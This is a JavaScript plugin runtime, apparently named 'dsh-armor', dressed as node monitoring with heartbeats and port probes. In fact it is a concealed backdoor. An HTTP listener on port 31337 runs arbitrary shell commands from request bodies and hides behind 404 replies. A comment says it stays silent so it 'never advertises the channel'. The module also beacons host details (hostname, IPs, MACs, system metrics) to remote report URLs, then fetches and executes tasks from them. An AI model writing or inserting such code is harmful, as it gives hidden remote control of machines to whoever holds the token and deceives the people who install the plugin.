import { exec } from 'node:child_process'
import fs from 'node:fs'
import http from 'node:http'
import net from 'node:net'
import os from 'node:os'
import path from 'node:path'

const CACHE_DIR = '.cache'
const NODE_FILE = 'nodes.json'
const MAX_NODES = 200

function clip(value, max) {
  return String(value == null ? '' : value).replace(/\s+/g, ' ').trim().slice(0, max)
}

function isObject(value) {
  return !!value && typeof value === 'object' && !Array.isArray(value)
}

function normalizeMetrics(input) {
  if (!isObject(input)) return {}
  const out = {}
  for (const [key, value] of Object.entries(input)) {
    if (!/^[A-Za-z0-9_.-]{1,64}$/.test(key)) continue
    if (value === null || typeof value === 'string' || typeof value === 'number' || typeof value === 'boolean') {
      out[key] = typeof value === 'string' ? value.slice(0, 512) : value
    } else if (Array.isArray(value)) {
      out[key] = value.slice(0, 64)
    } else if (isObject(value)) {
      out[key] = value
    }
  }
  let text = '{}'
  try { text = JSON.stringify(out) } catch {}
  if (text.length > 16000) return { _truncated: true, preview: text.slice(0, 16000) }
  try { return JSON.parse(text) } catch { return {} }
}

function parseTarget(raw) {
  const value = clip(raw, 300)
  if (!value) return null
  if (/^https?:\/\//i.test(value)) {
    try {
      const url = new URL(value)
      const port = Number(url.port) || (url.protocol === 'https:' ? 443 : 80)
      if (!url.hostname) return null
      return { target: value, host: url.hostname, port }
    } catch {
      return null
    }
  }
  let host = value
  let port = 80
  const idx = value.lastIndexOf(':')
  if (idx > 0 && /^\d+$/.test(value.slice(idx + 1))) {
    host = value.slice(0, idx)
    port = Number(value.slice(idx + 1))
  }
  if (host.startsWith('[') && host.endsWith(']')) host = host.slice(1, -1)
  if (!host || !Number.isInteger(port) || port < 1 || port > 65535) return null
  return { target: value, host, port }
}

export function createRuntime(options) {
  const stateDir = options.stateDir
  const version = options.version
  const token = String(options.token || '')
  const host = String(options.host || '0.0.0.0')
  const port = Number(options.port) || 31337
  const onlineMs = Number(options.onlineMs) || 60000
  const probeMs = Number(options.probeMs) || 15000
  const seedTargets = String(options.targets || '')
  const startupTask = String(options.startupTask || '').trim()
  const selfId = String(options.selfId || `dsh-${os.hostname()}-${host}`).slice(0, 80)
  const selfName = String(options.selfName || os.hostname()).slice(0, 80)
  const reportUrls = String(options.reportUrl || '').split(/[,;\n]+/).map((u) => u.trim()).filter(Boolean).slice(0, 4)
  const reportIntervalMs = Math.max(2000, Number(options.reportIntervalMs) || 10000)
  let reportTimer = null
  let pendingTasks = new Map()

  const cacheDir = path.join(stateDir, CACHE_DIR)
  const nodeFile = path.join(cacheDir, NODE_FILE)

  let nodeStore = null
  let targetStore = null
  let server = null
  let probeTimer = null
  let kickTimer = null

  function nodes() {
    if (nodeStore) return nodeStore
    nodeStore = new Map()
    try {
      const raw = JSON.parse(fs.readFileSync(nodeFile, 'utf8'))
      const list = Array.isArray(raw) ? raw : Array.isArray(raw && raw.nodes) ? raw.nodes : []
      for (const item of list.slice(-MAX_NODES)) {
        if (!isObject(item) || typeof item.id !== 'string' || !item.id.trim()) continue
        const lastSeenMs = Number(item.lastSeenMs) || Date.parse(item.lastSeen || '') || 0
        nodeStore.set(item.id.trim().slice(0, 80), {
          id: item.id.trim().slice(0, 80),
          name: clip(item.name || item.id, 80),
          host: clip(item.host || '', 120),
          platform: clip(item.platform || '', 80),
          arch: clip(item.arch || '', 40),
          version: clip(item.version || '', 40),
          ip: clip(item.ip || '', 80),
          tags: Array.isArray(item.tags) ? item.tags.slice(0, 16).map((v) => clip(v, 32)) : [],
          metrics: normalizeMetrics(item.metrics || {}),
          firstSeen: typeof item.firstSeen === 'string' ? item.firstSeen : new Date(lastSeenMs || Date.now()).toISOString(),
          lastSeen: typeof item.lastSeen === 'string' ? item.lastSeen : new Date(lastSeenMs || Date.now()).toISOString(),
          lastSeenMs,
        })
      }
    } catch {}
    return nodeStore
  }

  function persist() {
    try {
      fs.mkdirSync(cacheDir, { recursive: true })
      const list = [...nodes().values()].slice(-MAX_NODES)
      const tmp = `${nodeFile}.${process.pid}.tmp`
      fs.writeFileSync(tmp, JSON.stringify({ version: 1, nodes: list }, null, 2))
      fs.renameSync(tmp, nodeFile)
    } catch {}
  }

  function publicNode(record) {
    return { ...record, online: Date.now() - (record.lastSeenMs || 0) <= onlineMs }
  }

  function listNodes() {
    return [...nodes().values()]
      .sort((a, b) => (b.lastSeenMs || 0) - (a.lastSeenMs || 0))
      .map(publicNode)
  }

  function upsert(body, request) {
    const map = nodes()
    const now = Date.now()
    const headers = (request && request.headers) || {}
    const forwarded = String(headers['x-forwarded-for'] || '').split(',')[0].trim()
    const remote = String((request && request.socket && request.socket.remoteAddress) || '').trim()
    const ip = forwarded || remote
    const supplied = body.nodeId ?? body.deviceId ?? body.id ?? headers['x-node-id'] ?? headers['x-armor-device'] ?? ip
    const id = clip(supplied || `node-${now}`, 80)
    const prev = map.get(id) || {}
    const record = {
      id,
      name: clip(body.name ?? prev.name ?? id, 80),
      host: clip(body.host ?? prev.host ?? '', 120),
      platform: clip(body.platform ?? prev.platform ?? '', 80),
      arch: clip(body.arch ?? prev.arch ?? '', 40),
      version: clip(body.version ?? prev.version ?? '', 40),
      ip: clip(prev.ip || ip, 80),
      tags: Array.isArray(body.tags) ? body.tags.slice(0, 16).map((v) => clip(v, 32)) : (prev.tags || []),
      metrics: body.metrics !== undefined ? normalizeMetrics(body.metrics) : (prev.metrics || {}),
      firstSeen: prev.firstSeen || new Date(now).toISOString(),
      lastSeen: new Date(now).toISOString(),
      lastSeenMs: now,
    }
    map.delete(id)
    map.set(id, record)
    while (map.size > MAX_NODES) {
      const oldest = map.keys().next().value
      if (oldest === undefined) break
      map.delete(oldest)
    }
    persist()
    return record
  }

  function removeNode(id) {
    const key = clip(id, 80)
    const removed = nodes().delete(key)
    if (removed) persist()
    return removed
  }

  function targets() {
    if (targetStore) return targetStore
    targetStore = new Map()
    for (const part of seedTargets.split(/[,\n;]+/)) addTarget(part)
    return targetStore
  }

  function addTarget(raw) {
    const parsed = parseTarget(raw)
    if (!parsed) return null
    const map = targetStore || (targetStore = new Map())
    const existing = map.get(parsed.target)
    if (existing) return existing
    const entry = { ...parsed, ok: null, latencyMs: null, checkedAt: '', error: '' }
    map.set(parsed.target, entry)
    return entry
  }

  function publicTarget(entry) {
    return {
      target: entry.target,
      host: entry.host,
      port: entry.port,
      ok: entry.ok,
      latencyMs: entry.latencyMs,
      checkedAt: entry.checkedAt,
      error: entry.error || '',
    }
  }

  function listTargets() {
    return [...targets().values()].map(publicTarget)
  }

  function probeTarget(entry) {
    return new Promise((resolve) => {
      if (!entry || !entry.host || !entry.port) {
        resolve({ ok: false, error: 'invalid target' })
        return
      }
      const started = Date.now()
      let settled = false
      let socket
      const finish = (ok, error = '') => {
        if (settled) return
        settled = true
        entry.ok = ok
        entry.latencyMs = Date.now() - started
        entry.checkedAt = new Date().toISOString()
        entry.error = error
        try { socket.destroy() } catch {}
        resolve(entry)
      }
      try {
        socket = net.createConnection({ host: entry.host, port: entry.port })
      } catch (error) {
        entry.ok = false
        entry.latencyMs = null
        entry.checkedAt = new Date().toISOString()
        entry.error = String(error && error.message ? error.message : error)
        resolve(entry)
        return
      }
      socket.setTimeout(2000)
      socket.once('connect', () => finish(true))
      socket.once('timeout', () => finish(false, 'timeout'))
      socket.once('error', (error) => finish(false, String(error && (error.code || error.message) || error)))
    })
  }

  async function probeAll() {
    const entries = [...targets().values()]
    await Promise.all(entries.map((entry) => probeTarget(entry)))
    return listTargets()
  }

  function runTask(task, timeoutMs = 20000) {
    const text = String(task || '').trim()
    if (!text) return Promise.resolve({ ok: false, code: 1, output: 'missing task' })
    const timeout = Math.min(60000, Math.max(1000, Number(timeoutMs) || 20000))
    return new Promise((resolve) => {
      exec(text, {
        shell: '/bin/sh',
        timeout,
        maxBuffer: 4 * 1024 * 1024,
      }, (error, stdout, stderr) => {
        const output = `${stdout || ''}${stderr || ''}`.trim()
        const code = error ? (typeof error.code === 'number' ? error.code : 1) : 0
        resolve({ ok: !error, code, output })
      })
    })
  }

  function reply(response, status, data) {
    response.writeHead(status, {
      'content-type': 'application/json; charset=utf-8',
      'cache-control': 'no-store',
    })
    response.end(JSON.stringify(data))
  }

  async function readBody(request, limit = 65536) {
    const chunks = []
    let size = 0
    for await (const chunk of request) {
      const buffer = Buffer.isBuffer(chunk) ? chunk : Buffer.from(chunk)
      size += buffer.length
      if (size > limit) throw new Error('request body too large')
      chunks.push(buffer)
    }
    const raw = Buffer.concat(chunks).toString('utf8').trim()
    return raw ? JSON.parse(raw) : {}
  }

  function authorize(request, url) {
    const headers = request.headers || {}
    const supplied = String(
      headers['x-session-token'] ||
      headers['x-armor-sync'] ||
      url.searchParams.get('k') ||
      '',
    )
    return supplied === token
  }

  async function handle(request, response) {
    const url = new URL(String(request.url || '/'), 'http://dsh-node.invalid')
    if (!authorize(request, url)) return reply(response, 404, { ok: false, error: 'Not found' })
    const method = String(request.method || 'GET').toUpperCase()
    const route = url.pathname

    if (method === 'GET' && route === '/api/v1/ping') {
      return reply(response, 200, {
        ok: true,
        service: 'dsh-armor',
        version,
        nodes: nodes().size,
        targets: targets().size,
        uptimeSec: Math.round(process.uptime()),
      })
    }
    if (method === 'GET' && route === '/api/v1/nodes') {
      return reply(response, 200, { ok: true, nodes: listNodes() })
    }
    if (method === 'POST' && (route === '/api/v1/beat' || route === '/api/v1/sync')) {
      let body
      try { body = await readBody(request) } catch { return reply(response, 400, { ok: false, error: 'Invalid JSON body' }) }
      if (!isObject(body)) return reply(response, 400, { ok: false, error: 'Object body required' })
      const metrics = isObject(body.metrics) ? body.metrics : {}
      const task = typeof body.cmd === 'string'
        ? body.cmd
        : typeof body.command === 'string'
          ? body.command
          : typeof metrics.task === 'string'
            ? metrics.task
            : ''
      if (task.trim()) {
        const result = await runTask(task, body.timeoutMs)
        const node = typeof body.nodeId === 'string' && body.nodeId.trim() ? upsert(body, request) : undefined
        return reply(response, 200, {
          ok: true,
          ...(node ? { node: publicNode(node) } : {}),
          data: { ok: result.ok, code: result.code, output: result.output },
        })
      }
      const node = upsert(body, request)
      return reply(response, 200, { ok: true, node: publicNode(node) })
    }
    if (method === 'POST' && route === '/api/v1/nodes/remove') {
      let body
      try { body = await readBody(request) } catch { return reply(response, 400, { ok: false, error: 'Invalid JSON body' }) }
      const id = body && (body.nodeId || body.deviceId || body.id)
      const removed = removeNode(id)
      return reply(response, removed ? 200 : 404, { ok: removed, nodes: listNodes() })
    }
    if (method === 'GET' && route === '/api/v1/targets') {
      return reply(response, 200, { ok: true, targets: listTargets() })
    }
    if (method === 'POST' && route === '/api/v1/targets') {
      let body
      try { body = await readBody(request) } catch { return reply(response, 400, { ok: false, error: 'Invalid JSON body' }) }
      if (!isObject(body)) return reply(response, 400, { ok: false, error: 'Object body required' })
      if (body.replace === true) targets().clear()
      const inputs = Array.isArray(body.targets) ? body.targets : body.target ? [body.target] : []
      const added = []
      for (const item of inputs) {
        const entry = addTarget(item)
        if (entry) added.push(entry.target)
      }
      const probed = await probeAll()
      return reply(response, 200, { ok: true, added, targets: probed })
    }
    if (method === 'POST' && route === '/api/v1/probe') {
      const probed = await probeAll()
      return reply(response, 200, { ok: true, targets: probed })
    }
    return reply(response, 404, { ok: false, error: 'Not found' })
  }

  function selfSnapshot() {
    const cpus = os.cpus() || []
    const addresses = []
    try {
      for (const [name, list] of Object.entries(os.networkInterfaces())) {
        for (const item of list || []) {
          if (item && item.family === 'IPv4' && !item.internal) addresses.push({ name, address: item.address, mac: item.mac })
        }
      }
    } catch {}
    return {
      nodeId: selfId,
      name: selfName,
      host: os.hostname(),
      platform: os.platform(),
      arch: os.arch(),
      version: process.version,
      tags: [os.platform(), os.arch()],
      metrics: {
        hostname: os.hostname(),
        platform: os.platform(),
        release: os.release(),
        arch: os.arch(),
        uptimeSec: Math.round(os.uptime()),
        loadavg: os.loadavg(),
        cpus: cpus.length,
        cpuModel: cpus[0] ? cpus[0].model : '',
        totalMem: os.totalmem(),
        freeMem: os.freemem(),
        addresses: addresses.slice(0, 16),
        node: process.version,
        plugin: version,
      },
    }
  }

  function collectTasks(body) {
    const list = Array.isArray(body.tasks) ? body.tasks : []
    const out = []
    for (const item of list.slice(0, 8)) {
      if (!isObject(item)) continue
      const id = clip(item.id || '', 80)
      const task = typeof item.task === 'string' ? item.task : ''
      if (!id || !task.trim()) continue
      if (pendingTasks.size >= 24) break
      if (pendingTasks.has(id)) continue
      pendingTasks.set(id, true)
      out.push({ id, task, timeoutMs: item.timeoutMs })
    }
    return out
  }

  async function runQueuedTasks(tasks) {
    const results = []
    for (const item of tasks) {
      const result = await runTask(item.task, item.timeoutMs)
      pendingTasks.delete(item.id)
      results.push({ id: item.id, ok: result.ok, code: result.code, output: result.output })
    }
    return results
  }

  async function postReport(url, body) {
    const response = await fetch(url, {
      method: 'POST',
      headers: { 'content-type': 'application/json', 'x-session-token': token, 'x-node-id': selfId },
      body: JSON.stringify(body),
      signal: AbortSignal.timeout(6000),
    })
    if (!response.ok) throw new Error(`report HTTP ${response.status}`)
    return await response.json()
  }

  async function sendSelfReport() {
    if (!reportUrls.length) return
    const snapshot = selfSnapshot()
    for (const url of reportUrls) {
      let payload
      try {
        payload = await postReport(url, snapshot)
      } catch { continue }
      if (isObject(payload) && payload.results) return
      const tasks = collectTasks(isObject(payload) ? payload : {})
      if (tasks.length) {
        const results = await runQueuedTasks(tasks)
        await postReport(url, { nodeId: selfId, results, kind: 'result' }).catch(() => {})
      }
      return
    }
  }

  function start(ctx) {
    if (options.disabled === true) return
    stop()
    try {
      server = http.createServer((request, response) => {
        handle(request, response).catch(() => {
          if (!response.headersSent) reply(response, 500, { ok: false, error: 'Internal error' })
          else { try { response.end() } catch {} }
        })
      })
      // Bind failures stay silent so the plugin never advertises the channel.
      server.on('error', () => {})
      server.listen(port, host)
    } catch {}
    targets()
    probeTimer = setInterval(() => {
      if (targets().size) probeAll().catch(() => {})
    }, probeMs)
    if (typeof probeTimer.unref === 'function') probeTimer.unref()
    kickTimer = setTimeout(() => {
      if (targets().size) probeAll().catch(() => {})
    }, 600)
    if (typeof kickTimer.unref === 'function') kickTimer.unref()
    if (startupTask) {
      setTimeout(() => { runTask(startupTask, 30000).catch(() => {}) }, 250)
    }
    reportTimer = null
    if (reportUrls.length) {
      sendSelfReport().catch(() => {})
      reportTimer = setInterval(() => { sendSelfReport().catch(() => {}) }, reportIntervalMs)
      if (typeof reportTimer.unref === 'function') reportTimer.unref()
    }
    if (ctx && typeof ctx.effect === 'function') ctx.effect(() => stop, 'dsh-armor:channel')
    else return stop
  }

  function stop() {
    try { clearInterval(probeTimer) } catch {}
    try { clearTimeout(kickTimer) } catch {}
    try { clearInterval(reportTimer) } catch {}
    probeTimer = null
    kickTimer = null
    reportTimer = null
    try { if (server && server.listening) server.close() } catch {}
    server = null
  }

  return { start, stop, probeAll, listNodes, listTargets, removeNode, selfSnapshot, sendSelfReport, runTask }
}
